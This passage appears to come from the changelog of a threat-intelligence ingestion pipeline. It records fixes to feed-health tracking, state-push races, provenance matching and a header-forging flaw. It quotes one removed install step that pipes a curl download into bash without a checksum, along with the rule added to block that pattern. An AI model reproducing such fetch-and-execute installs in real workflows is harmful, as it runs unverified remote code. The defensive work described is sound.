dead feed among many (`rss_feeds` polls dozens) is not a failure of the source. The watchdog reads those
state files from outside the workflow and escalates a source with three consecutive failures or no
successful fetch for 72 hours; a source whose status says `skipped` (deliberately unconfigured) and the
tier-3 vendor stub do not page. `abuse_ch` now uses abuse.ch's keyed API and skips with an explanation
until `ABUSECH_AUTH_KEY` is set.

`last_error` is written to the committed state file, so it is scrubbed first: the value of any
secret-looking environment variable (in every spelling an exception can echo: raw, stripped, escaped,
URL-encoded, line by line) and URL query strings are removed centrally in `note_fetch`, and a request that
cannot be built records only the exception class. The state file for `abuse_ch` was observed live after the
change (run 48637371391): `status: skipped — ABUSECH_AUTH_KEY not configured`, `consecutive_failures: 0`, and
the true `last_successful_fetch` of 2026-10-21; the dispatched watchdog (run 48637565063) reported no ingest
anomaly.

### The shared scan helper, and why the first signal was a CI-only failure

Forty-two (later fifty-one) incident-family checks embed one file-listing helper that runs several greps in
parallel into a single pipe. On Linux a write larger than PIPE_BUF (4096 bytes) is not atomic, so a batch of
long paths could be spliced with another batch: corrupt names, duplicates and lost files, all hidden by
`2>/dev/null`. It never appeared on macOS, where the work was done, and surfaced as two failing assertions on
the Ubuntu runner. Reproduced in a Debian container (144 corrupt names in 6 of 25 runs; none with
`grep --line-buffered`), then fixed in every copy together with a second defect (a scan root named `vendor`,
`build` or `dist` was pruned whole). Mechanisms: `tests/lib/test_scan_helper.sh` (static check that every copy is
line-buffered and rooted; 12 repeated listings of 1,200 long-named files; six checks giving identical results
under a root named `vendor`; eight of its assertions fail on the old helper on Linux), and
`tests/run-tests-linux.sh`, which runs the suite in a Debian container so a Linux-only difference shows up before
CI. The roughly seventy legacy checks that exclude vendored code with `-not -path "*/vendor/*"` have the same
blind spot for a scan root whose own path contains that segment; that is recorded as OPEN_ITEMS row 35 and was not
changed here.

### Workflows no longer install by piping a download into a shell

`security-selfaudit.yml` and `workflow-lint.yml` installed actionlint with `bash <(curl …/download-actionlint.bash)`
from a tag, with no checksum. Both now download the release tarball and verify a pinned sha256 (identical to the
value in the release's own checksums file); the quality-gate invariant `inv.no-download-piped-to-shell` fails any
workflow line that pipes a download into a shell, and is proven against known-bad and known-good samples so a regex
that cannot match cannot pass. `action.yml` has the same pattern with a `latest` URL and is out of that invariant's
scope; recorded as OPEN_ITEMS row 33.

## Addendum 2026-12-11 — more sources of attack techniques, and what a dead feed looked like

The request was to keep up with the latest attacks and defences. Before adding sources, the existing ones were probed from a workstation, because a source list is only as good as the share of it that is alive. Of the 151 RSS, Atom and RDF feeds configured, 31 (21 percent) produced nothing usable: five returned 404, four had not published for between six months and four years (Threatpost closed in 2022), one timed out, one returned 403, fifteen returned an HTML page where a feed was expected, and the rest were empty or unreachable. The pipeline had no way to say so. A feed that failed to fetch or parse was printed to stderr and skipped, and an HTML page served with HTTP 200 counted as a successful request, so a run in which every response was unusable would have reported success. It is the `abuse_ch` outage again, one level down.

Four mechanisms changed. Each feed's health is now recorded in the committed state file (`.preston-check/state/rss_feeds.json`: last check, last success, consecutive failures, the time it started failing, the scrubbed last error, the item count), and a feed that is no longer configured drops out of it. A response that is not a feed counts as a failed request (`note_content_failure`), so an all-HTML run reads as a failed source under the rule from the earlier addendum. The parser reads RSS 2.0, Atom and RSS 1.0 (RDF) by local element name, where it previously read the first two only: JPCERT/CC publishes RDF, and an RDF feed produced zero items with no error. And feeds are fetched concurrently (eight at a time, with the shared fetch counters under a lock), because roughly 180 feeds at a 30-second timeout could take over an hour when many are down. The watchdog escalates only when a quarter of the feeds have been failing for two weeks (`check_feed_health`): with this many feeds a handful are always blocked from CI or between redesigns, and an alert per dead feed would be ignored.

The list now has 181 feeds. Nine were removed (seven closed, stale for over a year or returning 404 with no replacement, and two broken originals whose working twin was already listed), eleven were repointed to their current address (Mandiant moved to the Google Cloud blog; the Medium publications that now live on their own domain), and 39 were added, each probed live and fresh before it was listed. They fill the gaps the existing list had: attack-technique and detection content (the MITRE ATT&CK data releases, Sigma, Nuclei and Metasploit releases, Atomic Red Team, LOLBAS, LOLDrivers, the Exploit-DB repository), offensive research and exploit write-ups (watchTowr, Rapid7, the Zero Day Initiative's published advisories, GreyNoise), incident and on-chain security (Rekt, Web3 Is Going Great, DeFiHackLabs, ChainLight, Immunefi, TRM Labs), cloud and software supply chain (Wiz, Datadog Security Labs, Orca, Socket, StepSecurity, JFrog, ReversingLabs, Checkmarx, Aikido, Sonatype, GitHub Security Lab), AI agents and prompt injection (Embrace The Red, Simon Willison's prompt-injection tag, OWASP GenAI, NVIDIA's security blog) and government advisories (CISA advisories and ICS advisories, the FBI's IC3 public service announcements, the Canadian Cyber Centre, New Zealand's NCSC, JPCERT/CC). Rekt returned HTTP 500 when probed and was kept for its coverage; the health record will say whether it is alive from CI.

One structured source was added, `defillama_hacks`: DeFiLlama's database of DeFi and crypto incidents (1,403 when probed, the newest from 8 December 2026), where each incident carries the technique used (spot-price manipulation, a leaked hot-wallet key, reentrancy), the loss, the chains and a written account. That is how an attack was done, not only what was affected, which the advisory databases do not carry. The first run emits only the last 90 days and marks the rest as seen, so the synthesis budget is not spent on years-old incidents; severity follows the loss (critical from 10 million dollars, high from 1 million); an incident with no technique or classification is recorded with lower confidence; a payload that is not a list is a failed request, not an empty success. It runs on the six-hourly cycle with the other proactive sources and in the manual "all tier 1" group, and its candidates go through the same verification wall as every other source.

Not verified from here: fifteen feeds returned HTML to a workstation client (some publishers challenge unknown clients, and GitHub's runners may fare differently), and a few more were empty, blocked or unreachable. They are left in place deliberately; their health record in CI will show which are alive, and the watchdog rule above is what notices if too many are not. Sources that need credentials (vendor feeds, paywalled trackers) and sources that cannot be fetched politely without a key are out of scope until someone provides the credential.

Verifying the change in CI found two more defects, both fixed. A newly listed feed was treated as entirely new: the first run queued 2,203 candidates (one feed alone held 747 items). Raw volume is not a cost problem, because the correlator drops a proactive-only record unless a second source corroborates it, but a years-old post can corroborate a new one by accident. A feed with no health record now queues its newest ten items and marks the rest of its back catalogue as seen. And the run's state never reached master: two ingests dispatched together raced, the second push was rejected as non-fast-forward, and `git push origin HEAD:master || true` hid it, so the run reported success with its queue and per-feed health lost. Four workflows ended that way (the ingest, drift detection, the dual-use audit and the telemetry aggregation). They now push through `tools/push-state.sh`, which rebases over concurrent pushes, replaying the run's own commit so its per-source state wins and the derived `correlated.json` is its own, and exits non-zero with a message that the state was not saved when it cannot push. It is not a way to put unreviewed code on master either: workflows can be dispatched from any ref, and replaying a feature branch's commits would succeed where a plain push is rejected, so the script refuses unless it runs on the target branch, exactly one commit is ahead (the run's own state commit) and every path that commit changes matches a pattern the calling workflow declares, checked again after every rebase. Mechanisms: `tests/lib/test_push_state.sh` uses a real bare remote and two real clones and includes the reproduction of the old behaviour, and the quality-gate invariant `inv.state-push-not-swallowed` fails any workflow that hides a failed push, proven on known-bad and known-good lines and against the old workflows.

The same verification showed that a source can be fetched and still be inert. For a record with no CVE id the correlator's key is `source:source_id`, which no second source can share, so a proactive record could never satisfy the two-source rule and was dropped: everything the new feeds publish without a CVE, and all 107 DeFiLlama incidents the first run queued (DeFi exploits almost never have a CVE), would have gone nowhere. A source can now mark a record `standalone` when it is curated and structured and carries a label, the way DeFiLlama's incidents carry a technique or a classification. Such a record passes the rule on its own and is written with `proactive_only` and `standalone_only` set; at most 25 are written to `correlated.json` per run, strongest first (confidence, then severity, then recency). That cap bounds the file, not the spend, and the next paragraph records that the first version of this change claimed otherwise. Blog posts and feed items without a label are unchanged: they still need a second source, which in practice means a shared CVE. Mechanism: `CorrelatorTests` (a standalone record passes, an unflagged one is still dropped, the cap keeps the strongest and spares corroborated records) and the DeFiLlama test that only a labelled incident is standalone.

Review of that change then showed two things it claimed were not so, and both are corrected. First, standalone records were quarantined downstream only by accident. Orchestrate found a candidate's correlated record by testing whether any correlated id, lowercased with dashes and underscores removed, appeared inside the candidate's filename, and took the first hit in confidence order. DeFiLlama ids contain a colon, which that normalisation kept, so they never matched their own record: the candidate lost its metadata (its attestation named no sources), which happened to fail closed. An id that did match matched the wrong record. A standalone candidate whose id embedded another record's id, in a case the correlator's case-sensitive CVE pattern does not read as a CVE, took that record's authoritative sources and was shipped as verified, and the files for CVE-2024-12345 matched the record for CVE-2024-1234. Synthesize now writes the record itself beside each candidate (`<check>.provenance.json`), orchestrate reads exactly that file, a candidate with no readable sidecar names no sources and is held as uncorroborated, and a record flagged `standalone_only` or `proactive_only` is never corroborated whatever sources it names. No authoritative source (`kev`, `ghsa`, `nvd`, `osv`) is proactive, so nothing promoted before this change is affected.

Second, the cap of 25 was not a spend control. Synthesis processes five records per run and only skipped ids that already had a check in the accepted tier, so a record held in the proposed tier was synthesized again on every run: `checks/community/proposed` held 65 checks for a single CVE when this was looked at, and a burst of standalone records would have taken the same top five slots every six hours. Synthesize now skips any id that already has a check in either tier, read from the header it renders (exact and case-insensitive, never the generated body and never a substring of a filename), serves every corroborated record first, gives records that rest on one proactive signal one slot in five (never fewer than one, refined below) and prints how many it deferred. The correlator's cap stays at 25 because lowering it would discard a burst where the quota defers it. The CVE id pattern now has one definition, in `ingest_common.py`, used by the four ingest sources that record a linked CVE and by the correlator: case-insensitive, normalised to upper case, and bounded so a longer number is not cut into a different id. Mechanisms: `ProvenanceTests` (the bypass reproduced with the filenames synthesize actually writes, the prefix collision, a missing and a corrupt sidecar, both flags), `SynthesisBudgetTests` (held in either tier, prefix, case, a body that spells another id, the quota and its scaling, ordering) and `CorrelatorIdentifierTests`; 17 of the 19 fail on the previous code and the other two pin behaviour that must not change. The 65 existing duplicates in the proposed tier are not touched by this change.

The review of that fix then found three defects in the fix itself, all corrected. Treating a record held in the proposed tier as finished was wrong: a record seeded from proactive text alone would stay unverified forever, even after KEV or NVD corroborated it, and anyone able to publish a post could pre-seed an id that way to keep a real vulnerability out of the verified tier. Synthesize now keeps the tiers apart: an id in the accepted tier is always skipped, an id in the proposed tier is skipped only while the record is still uncorroborated, and a record that has since gained an authoritative source is synthesized again so that it ships as verified. Second, the quota keyed on one flag, `standalone_only`, so the single-source proactive records the Reddit workflow appends directly to `correlated.json` never reached it. Records are now classified by what they rest on (`corroboration.is_single_signal`: a standalone record, or proactive text from fewer than two distinct sources), and the function that decides whether a record counts as corroborated is the one orchestrate uses to route a check to the shipped or the unverified tier (`tools/corroboration.py`), so what synthesize skips and what orchestrate ships cannot drift apart. Third, the id was read from the header with `str.splitlines()`, which also breaks lines at U+2028, U+2029, NEL, vertical tab, form feed and the file, group and record separators, where bash breaks only at newline, and `_sanitize_meta_field` removed only CR and LF. A title containing one of them could forge a `description:` line and make synthesize believe a chosen incident was already held, so it was never synthesized. The renderer now replaces every one of those characters, the reader splits on newline only, anchors on the machine-written prefix and ends the block only at a line that is exactly the terminator.

Other Python tools read the same header (the promotion notifier, the AI add-on's `parse_meta`, the candidate validator) and also use `splitlines()`. They are left unchanged on purpose: removing the characters where the header is written closes the vector for all of them at once, whereas editing a gate's reader risks changing what it accepts. What makes that safe is checked, not assumed: `HeaderIntegrityTests` fails if any committed check header (1,434 today) contains a character that readers could disagree about, and its guard is shown to detect a forged header. `sandbox_validate` strips the block with a regex whose `\s` is wider than bash's idea of whitespace, but the difference makes it parse more of the file as code, not less, so it fails in the safe direction. Mechanisms: `SynthesisBudgetTests` (tiers, corroboration, the quota classification, the forged line, every separator in the reader and the renderer), `CorroborationTests` (one definition, both predicates over a table) and `HeaderIntegrityTests`; nine of the new tests fail on the previous code and the rest pin behaviour that must not change.

Dispatching the orchestrate workflow to watch the merged change run (run 48720280803) showed it working as intended on the corroborated path: five records synthesized, two promoted through their provenance sidecars, three rejected at validation. The run still failed, in the `Lint generated checks` step, and that failure is separate from this change: one model-written check (`1804-cve-2026-137097-strict.sh`) carried an unused variable (SC2034), and because the step runs after orchestrate has already promoted the run's checks, that one rejection failed the whole run and discarded the two good promotions with it. Two of the last thirty runs ended this way (seventeen of the other failures were the stuck promotion-PR mode closed on 9 December, and three scheduled runs have succeeded since). The same two checks, strict `shellcheck -S warning` and `tools/lint-check.sh`, now run as a gate on each candidate inside `orchestrate.process_candidate`, directly after the sandbox gate and before validation and the adversarial round, so a candidate that cannot pass lint is rejected as `rejected:lint`, routed to the retry queue on its own, and costs no model spend. The workflow step stays as the backstop for whatever lands. `lint-check.sh` is run under the interpreter orchestrate itself uses, because without `bashlex` on `PATH` its sandbox step falls back to a stricter regex mode that rejects checks CI accepts. If `shellcheck` is not installed where orchestrate runs, the gate says so in the candidate's summary rather than passing silently, and the workflow step installs and runs it. Mechanism: `LintGateTests` (a clean check passes, the unused-variable check fails on SC2034, a check without required metadata fails, a missing `shellcheck` is reported, a lint failure stops the candidate before validation, and one failing candidate does not stop the next one); all seven fail on the previous code.
